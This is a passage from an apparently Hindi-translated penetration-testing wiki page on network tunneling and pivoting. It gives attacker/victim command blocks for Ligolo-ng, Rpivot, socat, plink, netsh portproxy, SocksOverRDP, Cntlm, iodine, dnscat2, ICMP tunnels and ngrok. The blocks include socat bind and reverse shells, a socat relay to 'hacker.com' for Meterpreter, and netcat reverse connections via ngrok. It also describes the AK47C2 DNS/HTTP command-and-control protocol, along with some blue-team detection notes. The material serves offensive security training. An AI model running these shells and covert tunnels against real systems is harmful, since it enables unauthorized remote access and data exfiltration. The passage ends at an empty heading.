> अपस्ट्रीम प्रोजेक्ट चेतावनी देता है कि उसके अंतर्निहित सेल्फ़-साइन्ड प्रमाणपत्र को गोपनीयता सुरक्षा न मानें। मान्य कस्टम प्रमाणपत्र के साथ `--tls-verify-certificate` (या mTLS) को प्राथमिकता दें, जब तक रिमोट पहुँच जानबूझकर न हो, प्रॉक्सी लिसनर को लूपबैक पर रखें, और गोपनीयता महत्वपूर्ण होने पर पहले से सुरक्षित प्रोटोकॉल को टनल करें।<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Ligolo-ng की क्विकस्टार्ट में प्रॉक्सी पर TUN इंटरफ़ेस, एजेंट के लिए प्रमाणपत्र-फ़िंगरप्रिंट सत्यापन और टनल किए गए नेटवर्क के लिए रूट सेटअप का दस्तावेज़ है।<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>टनलिंग

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>एजेंट बाइंडिंग और लिसनिंग

Ligolo-ng एजेंट पर ऐसे लिसनर जोड़ सकता है जो प्रॉक्सी-साइड पते पर फ़ॉरवर्ड करते हैं, और एजेंट की स्थानीय सेवाओं तक पहुँचने के लिए इसकी आरक्षित `240.0.0.0/4` रेंज को रूट किया जा सकता है।<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>एजेंट के स्थानीय पोर्ट तक पहुँचें

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot पीड़ित से रिवर्स टनल शुरू करता है और अटैकर के लूपबैक पते पर SOCKS4 प्रॉक्सी उपलब्ध कराता है; इसकी README में NTLM-प्रॉक्सी क्रेडेंशियल और हैश विकल्पों का भी दस्तावेज़ है।<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

**NTLM प्रॉक्सी** के ज़रिए पिवट करें

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` और `PROXY` जैसे एड्रेस प्रकारों को संयोजित करता है; नीचे दिए गए उदाहरण उन दस्तावेज़ीकृत एंडपॉइंट को मिलाते हैं।<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>बाइंड शेल

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>रिवर्स शेल

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>सॉक्स के माध्यम से Port2Port

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>SSL Socat के माध्यम से Meterpreter

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

आप socat के दस्तावेज़ीकृत `PROXY` एड्रेस प्रकार का उपयोग करके **बिना प्रमाणीकरण वाले प्रॉक्सी** से होकर जा सकते हैं। इसके लिए पीड़ित के कंसोल में पिछली कमांड के बजाय यह पंक्ति चलाएँ।<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>SSL Socat टनल

**/bin/sh कंसोल**

दोनों ओर प्रमाणपत्र बनाएँ: क्लाइंट और सर्वर

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>रिमोट Port2Port

स्थानीय SSH पोर्ट (22) को अटैकर होस्ट के 443 पोर्ट से कनेक्ट करें

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink, PuTTY का कमांड-लाइन कनेक्शन टूल है, जिसमें `ssh` जैसे SSH फ़ॉरवर्डिंग विकल्प हैं।<sup>[[22]](#references)</sup>

SSH पोर्ट के लिए बड़े अक्षर वाला `-P` इस्तेमाल करें। `-pw` संगतता के लिए रखा गया है, लेकिन यह पासवर्ड को प्रक्रिया सूची में उजागर करता है; जहाँ संभव हो, कुंजी प्रमाणीकरण या `-pwfile` को प्राथमिकता दें।<sup>[[22]](#references)[[23]](#references)</sup>

चूँकि यह बाइनरी पीड़ित पर चलाई जाएगी और यह एक SSH क्लाइंट है, इसलिए रिवर्स कनेक्शन के लिए SSH सेवा और पोर्ट खोलें; नीचे दिए गए उदाहरण में स्थानीय रूप से पहुँच योग्य पोर्ट को अटैकर की मशीन पर फ़ॉरवर्ड करने के लिए `-R` का उपयोग किया गया है।<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### Port2Port

स्थायी `portproxy` नियम बनाते या बदलते समय, होस्ट के लिए आवश्यक अनुमतियों वाले संदर्भ का उपयोग करें। Microsoft नीचे इस्तेमाल किए गए `v4tov4` के जोड़ने, दिखाने और हटाने के तरीके दस्तावेज़ करता है।<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>शेड्यूल किए गए टास्क के माध्यम से `portproxy` तैनात करना

जब एडमिनिस्ट्रेटिव क्रेडेंशियल उपलब्ध हों, तो रिमोट Task Scheduler निष्पादन से कोई समर्पित रिले अपलोड किए बिना नेटिव फ़ॉरवर्डिंग नियम इंस्टॉल किया जा सकता है। उदाहरण के लिए, [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) किसी पिवट को TCP/443 पर सुनने और कनेक्शन को आंतरिक SMB सेवा तक रिले करने के लिए इस्तेमाल किया जा सकता है।<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

यह नियम स्थायी होता है, इसलिए `netsh interface portproxy show v4tov4` से इसकी सूची देखें और परीक्षण के बाद इसे स्पष्ट रूप से हटाएँ। याद रखें कि `portproxy` केवल फ़ॉरवर्डिंग की सुविधा देता है; होस्ट फ़ायरवॉल को भी सुनने वाले पोर्ट की अनुमति देनी होगी।<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>WinDivert के साथ स्रोत-आधारित पोर्ट छद्मावरण

पैकेट ड्राइवर लोड करने के लिए प्रशासनिक पहुँच मिलने पर, Windows इम्प्लांट अपने लिसनर को एक ऊँचे स्थानीय पोर्ट पर रख सकता है, जबकि चुने गए नियंत्रक को किसी मौजूदा सेवा पोर्ट के रूप में दिखता है। बताए गए WinDivert डिज़ाइन में, इनबाउंड फ़िल्टर **दोनों**—सार्वजनिक TCP गंतव्य पोर्ट और कॉन्फ़िगर किए गए स्रोत IP—से मेल खाता था, गंतव्य को बैकडोर के स्थानीय लिसनर पर पुनर्लिखित करता था और आउटबाउंड स्रोत पोर्ट को सार्वजनिक सेवा पोर्ट पर पुनर्लिखित करता था। `netsh portproxy` या किसी सामान्य [PortBender रीडायरेक्ट](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md) के विपरीत, यह फ़िल्टर अन्य स्रोत पतों के लिए सार्वजनिक पोर्ट को वैध सेवा के इस्तेमाल हेतु उपलब्ध रखता है।<sup>[[68]](#references)</sup>

इम्प्लांट ने पुनर्निर्देशित कनेक्शनों में `0x11223344` की जाँच की; केवल मेल खाने वाले सत्र ही कमांड प्रोसेसिंग तक पहुँचे। इसने मेल न खाने वाले सत्रों को `127.0.0.1:<external_port>` पर वास्तविक सेवा तक अग्रेषित किया, इसलिए गलत ट्रिगर से सेवा बाधित होना ज़रूरी नहीं है। इस पैटर्न के लिए ड्राइवर, एक आंतरिक लिसनर, स्रोत फ़िल्टरिंग, **द्विदिश** पोर्ट री-राइटिंग और एक कार्यशील फ़ॉलबैक पथ आवश्यक हैं; केवल आने वाले पैकेटों को री-राइट करने से जवाबों में अपेक्षित बाहरी पोर्ट बरकरार नहीं रहता।<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP और Proxifier

आपके पास **सिस्टम पर RDP पहुँच** होनी चाहिए।\
डाउनलोड करें:

SocksOverRDP, मौजूदा RDP सत्र पर SOCKS5 कनेक्शन ले जाने के लिए Remote Desktop Dynamic Virtual Channels का उपयोग करता है; क्लाइंट प्लगइन `127.0.0.1:1080` पर सुनता है, जबकि सर्वर घटक RDP लक्ष्य पर चलता है।<sup>[[25]](#references)</sup>

1. [SocksOverRDP x64 बाइनरी](https://github.com/nccgroup/SocksOverRDP/releases) - यह टूल Windows के Remote Desktop Service फ़ीचर के `Dynamic Virtual Channels` (`DVC`) का उपयोग करता है। DVC, **RDP कनेक्शन पर पैकेट टनल करने** के लिए ज़िम्मेदार है।
2. [Proxifier पोर्टेबल बाइनरी](https://www.proxifier.com/download/#win-tab)

अपने क्लाइंट कंप्यूटर पर **`SocksOverRDP-Plugin.dll`** को इस तरह लोड करें:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

अब हम **कनेक्ट** कर सकते हैं **पीड़ित** से **RDP** के ज़रिए, **`mstsc.exe`** का इस्तेमाल करके, और हमें एक **प्रॉम्प्ट** मिलना चाहिए, जिसमें बताया जाए कि **SocksOverRDP प्लगइन सक्षम है**, और यह **सुन रहा होगा** **127.0.0.1:1080** पर।

**कनेक्ट** करें **RDP** के ज़रिए और पीड़ित मशीन पर `SocksOverRDP-Server.exe` बाइनरी अपलोड करके चलाएँ:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

अब, अपनी मशीन (हमलावर) पर पुष्टि करें कि पोर्ट 1080 सुन रहा है:

```
netstat -antb | findstr 1080
```

अब आप उस पोर्ट के ज़रिए ट्रैफ़िक को प्रॉक्सी करने के लिए [**Proxifier**](https://www.proxifier.com/) का इस्तेमाल कर सकते हैं।<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>RDP वर्चुअल-चैनल की खोज

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) एक और RDP वर्चुअल-चैनल टनल है; इसका डिफ़ॉल्ट चैनल नाम `rdp2tcp` है, हालाँकि ऑपरेटर कोई दूसरा नाम चुन सकता है।<sup>[[56]](#references)</sup> चैनल बनाना और बंद करना `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` में इवेंट आईडी **132** और **148** के रूप में दर्ज होता है। `rdp2tcp` और असामान्य/रैंडम चैनल नामों को खोजें, फिर उनकी तुलना अपेक्षित चैनलों जैसे `XPSRD`, `cliprdr` और `Microsoft::Windows::RDS::DisplayControl` से करें।<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Windows GUI ऐप्स को प्रॉक्सी से चलाएँ

आप [**Proxifier**](https://www.proxifier.com/) का उपयोग करके Windows GUI ऐप्स को प्रॉक्सी के ज़रिए नेविगेट करा सकते हैं।<sup>[[26]](#references)</sup>\
**Profile -> Proxy Servers** में SOCKS सर्वर का IP और पोर्ट जोड़ें।\
**Profile -> Proxification Rules** में प्रॉक्सी से चलाए जाने वाले प्रोग्राम का नाम और उन IP के कनेक्शन जोड़ें जिन्हें आप प्रॉक्सी करना चाहते हैं; Proxifier के नियम ऐप्लिकेशन, लक्षित होस्ट और पोर्ट के आधार पर मिलान कर सकते हैं।<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>NTLM प्रॉक्सी के ज़रिए टनल करें

पहले बताए गए टूल **Rpivot** के ज़रिए NTLM-प्रमाणीकरण वाली प्रॉक्सी से रिले किया जा सकता है। **OpenVPN** को भी auth फ़ाइल और NTLMv2 विधि के साथ कॉन्फ़िगर करने पर ऐसी प्रॉक्सी के ज़रिए रूट किया जा सकता है; यह प्रॉक्सी से होकर गुजरना है, प्रॉक्सी प्रमाणीकरण को बायपास करना नहीं।<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm अपस्ट्रीम NTLM प्रॉक्सी से प्रमाणीकरण करता है, स्थानीय लिसनर उपलब्ध कराता है और किसी स्थानीय टनल पोर्ट को गंतव्य सेवा से मैप कर सकता है; इसके बाद क्लाइंट उस स्थानीय पोर्ट का उपयोग कर सकते हैं।<sup>[[29]](#references)</sup>\
उदाहरण के लिए, फ़ॉरवर्ड पोर्ट 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

अब, यदि आप उदाहरण के लिए पीड़ित मशीन पर **SSH** सेवा को पोर्ट 443 पर सुनने के लिए सेट करते हैं, तो आप हमलावर के पोर्ट 2222 के ज़रिए उससे कनेक्ट कर सकते हैं।<sup>[[29]](#references)</sup>\
आप एक **meterpreter** का भी उपयोग कर सकते हैं, जो localhost:443 से कनेक्ट हो, जबकि हमलावर पोर्ट 2222 पर सुन रहा हो।<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) Microsoft का .NET रिवर्स-प्रॉक्सी टूलकिट है। इसे यहाँ देखें: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy)।<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>DNS टनलिंग

### <span class="translation-source-anchor" id="iodine"></span>आयोडीन

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine DNS क्वेरी के ज़रिए IPv4 टनल बनाता है और TUN इंटरफ़ेस का उपयोग करता है; दस्तावेज़ में दिए गए सेटअप के लिए, दोनों सिरों पर ये इंटरफ़ेस बनाने हेतु आवश्यक विशेषाधिकार चाहिए।<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

DNS ट्रांसपोर्ट में सीधे TCP की तुलना में अधिक ओवरहेड होता है और यह आमतौर पर धीमा होता है; आप इस टनल के ज़रिए एक कंप्रेस्ड SSH कनेक्शन बना सकते हैं, इसके लिए इस्तेमाल करें:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**इसे यहाँ से डाउनलोड करें**](https://github.com/iagox86/dnscat2)।

Dnscat2, DNS के माध्यम से एक एन्क्रिप्टेड कमांड-एंड-कंट्रोल चैनल स्थापित करता है; नीचे दिए गए सर्वर और क्लाइंट कमांड इसके दस्तावेज़ीकृत उपयोग के अनुसार हैं।<sup>[[32]](#references)</sup>

इसके बजाय, यदि आपके पास **अनएन्क्रिप्टेड DNSCat डेटा निष्कासन** का कैप्चर है, तो [DNSCat PCAP डिकोडिंग और स्ट्रीम पुनर्प्राप्ति](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md) देखें। उस फॉरेंसिक कार्यप्रवाह की पूर्वापेक्षाएँ एन्क्रिप्टेड टनल सेट अप करने की पूर्वापेक्षाओं से अलग हैं।

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**PowerShell में**

PowerShell में dnscat2 क्लाइंट चलाने के लिए आप [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) का उपयोग कर सकते हैं; इसकी README नीचे दिखाए गए `Start-Dnscat2` पैरामीटरों का विवरण देती है।<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**dnscat के साथ पोर्ट फ़ॉरवर्डिंग**

Dnscat2 का इंटरैक्टिव `listen` कमांड, एक स्थानीय लिसनर को किसी रिमोट होस्ट और पोर्ट से मैप करता है।<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>Proxychains DNS बदलें

Proxychains-ng, डायनेमिक रूप से लिंक किए गए TCP कनेक्शनों को हुक करता है और UDP या ICMP को वहन नहीं कर सकता; DNS प्रॉक्सीइंग कॉन्फ़िगर की जा सकती है, इसलिए किसी तय सार्वजनिक रिज़ॉल्वर को मान लेने के बजाय इंस्टॉल की गई `proxychains.conf` और रिज़ॉल्वर हेल्पर की जाँच करें। पुरानी `proxyresolv` स्क्रिप्ट, रिज़ॉल्वर चुनने के लिए `PROXY_DNS_SERVER` उपलब्ध कराती हैं; आंतरिक नामों की आवश्यकता होने पर पिवट से पहुँच योग्य रिज़ॉल्वर का उपयोग करें।<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Go में टनल

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>कस्टम DNS TXT / HTTP JSON C2 (AK47C2)

Storm-2603 अभिनेता ने एक **दो-चैनल C2 ("AK47C2")** बनाया, जो कॉर्पोरेट नेटवर्कों पर शायद ही कभी ब्लॉक होने वाले केवल *आउटबाउंड* **DNS** और **सादे HTTP POST** ट्रैफ़िक का दुरुपयोग करता है।<sup>[[2]](#references)</sup>

1. **DNS मोड (AK47DNS)**
   • 5 अक्षरों वाला एक यादृच्छिक SessionID बनाता है (उदा. `H4T14`)।  
   • *कार्य अनुरोधों* के लिए `1` या *परिणामों* के लिए `2` को आगे जोड़ता है और अलग-अलग फ़ील्ड (फ़्लैग, SessionID, कंप्यूटर का नाम) को संयोजित करता है।  
   • हर फ़ील्ड को **ASCII कुंजी `VHBD@H` से XOR-एन्क्रिप्ट** किया जाता है, हेक्स में बदला जाता है और डॉट से जोड़ दिया जाता है—अंत में हमलावर-नियंत्रित डोमेन आता है:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • अनुरोध, **TXT** (और फ़ॉलबैक **MG**) रिकॉर्ड के लिए `DnsQuery()` का उपयोग करते हैं।  
   • जब प्रतिक्रिया 0xFF बाइट से अधिक हो जाती है, तो बैकडोर डेटा को 63-बाइट के टुकड़ों में **खंडित** करता है और ये मार्कर जोड़ता है:
     `s<SessionID>t<TOTAL>p<POS>` ताकि C2 सर्वर उन्हें सही क्रम में लगा सके।

2. **HTTP मोड (AK47HTTP)**
   • JSON एनवेलप बनाता है:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • पूरे ब्लॉब पर XOR-`VHBD@H` लागू करके उसे हेक्स में बदला जाता है → फिर `Content-Type: text/plain` हेडर के साथ **`POST /`** के बॉडी के रूप में भेजा जाता है।
   • जवाब भी उसी एन्कोडिंग का अनुसरण करता है और `cmd` फ़ील्ड को `cmd.exe /c <command> 2>&1` के साथ निष्पादित किया जाता है।

ब्लू टीम के नोट्स
• ऐसे असामान्य **TXT क्वेरी** खोजें जिनका पहला लेबल लंबा हेक्साडेसिमल हो और जो हमेशा किसी एक दुर्लभ डोमेन पर समाप्त हों।  
• ASCII-hex के बाद आने वाली एक स्थिर XOR कुंजी को YARA से आसानी से पहचाना जा सकता है: `6?56484244?484` (हेक्स में `VHBD@H`)।  
• HTTP के लिए, ऐसे text/plain POST बॉडी को फ़्लैग करें जिनमें केवल हेक्स हो और बाइटों की संख्या दो का गुणज हो।

{{#note}}
यह चैनल हर सब-डोमेन लेबल को DNS की 63-ऑक्टेट सीमा के भीतर रखता है, लेकिन केवल प्रोटोकॉल के अनुरूप होना इसे छिपा हुआ नहीं बनाता; दुर्लभ डोमेन, लंबे हेक्साडेसिमल लेबल और क्वेरी की मात्रा अब भी पहचान के संकेत हैं।<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>ICMP टनलिंग

### <span class="translation-source-anchor" id="hans"></span>हंस

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans, TUN डिवाइस और ICMP इको अनुरोधों का उपयोग करके IPv4-over-ICMP टनल का दस्तावेज़ देता है; सेटअप के लिए इंटरफ़ेस बनाने हेतु पर्याप्त विशेषाधिकार आवश्यक हैं।<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**इसे यहाँ से डाउनलोड करें**](https://github.com/utoni/ptunnel-ng.git)।

ptunnel-ng, ICMP के ज़रिए TCP कनेक्शन भेजता है और प्रॉक्सी, स्थानीय लिसनर, गंतव्य होस्ट और गंतव्य पोर्ट के लिए नीचे दिखाए गए `-p`, `-l`, `-r` और `-R` विकल्पों का उपयोग करता है।<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) एक एजेंट है, जो सुरक्षित टनल के ज़रिए स्थानीय नेटवर्क सेवाओं को ऑनलाइन उपलब्ध कराता है; इसकी CLI में HTTP, TCP और फ़ाइल URL एंडपॉइंट दर्ज हैं, और दिखाया गया एंडपॉइंट होस्टनेम एंडपॉइंट तथा खाते के अनुसार बदल सकता है।<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>इंस्टॉलेशन

- खाता बनाएँ: https://ngrok.com/signup
- क्लाइंट डाउनलोड:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>बुनियादी उपयोग

**दस्तावेज़ीकरण:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/)।

_ज़रूरत पड़ने पर एजेंट प्रमाणीकरण और TLS विकल्पों का भी समर्थन करता है।<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>TCP टनलिंग

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>HTTP के ज़रिए फ़ाइलें उपलब्ध कराना

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>HTTP अनुरोधों की निगरानी

_XSS, SSRF, SSTI आदि के लिए उपयोगी..._\
स्टैंडअलोन एजेंट अपना HTTP निरीक्षण इंटरफ़ेस डिफ़ॉल्ट रूप से `http://127.0.0.1:4040` पर उपलब्ध कराता है; यह इंटरफ़ेस HTTP ट्रैफ़िक के लिए है।<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>आंतरिक HTTP सेवा की टनलिंग

`--host-header=rewrite` विकल्प, अपस्ट्रीम HTTP `Host` हेडर को स्थानीय सेवा से मेल खाने के लिए फिर से लिखता है।<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>ngrok.yaml का सरल कॉन्फ़िगरेशन उदाहरण

यह ngrok Agent Config v2 का उपयोग करता है; नामित टनल में `proto` और `addr` का उपयोग होता है और इन्हें `ngrok start` से शुरू किया जाता है।<sup>[[42]](#references)</sup> इससे 3 टनल खुलती हैं:

- 2 TCP
- /tmp/httpbin/ से स्थिर फ़ाइलें उपलब्ध कराने वाली 1 HTTP टनल

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Microsoft डेवलपर टनल्स

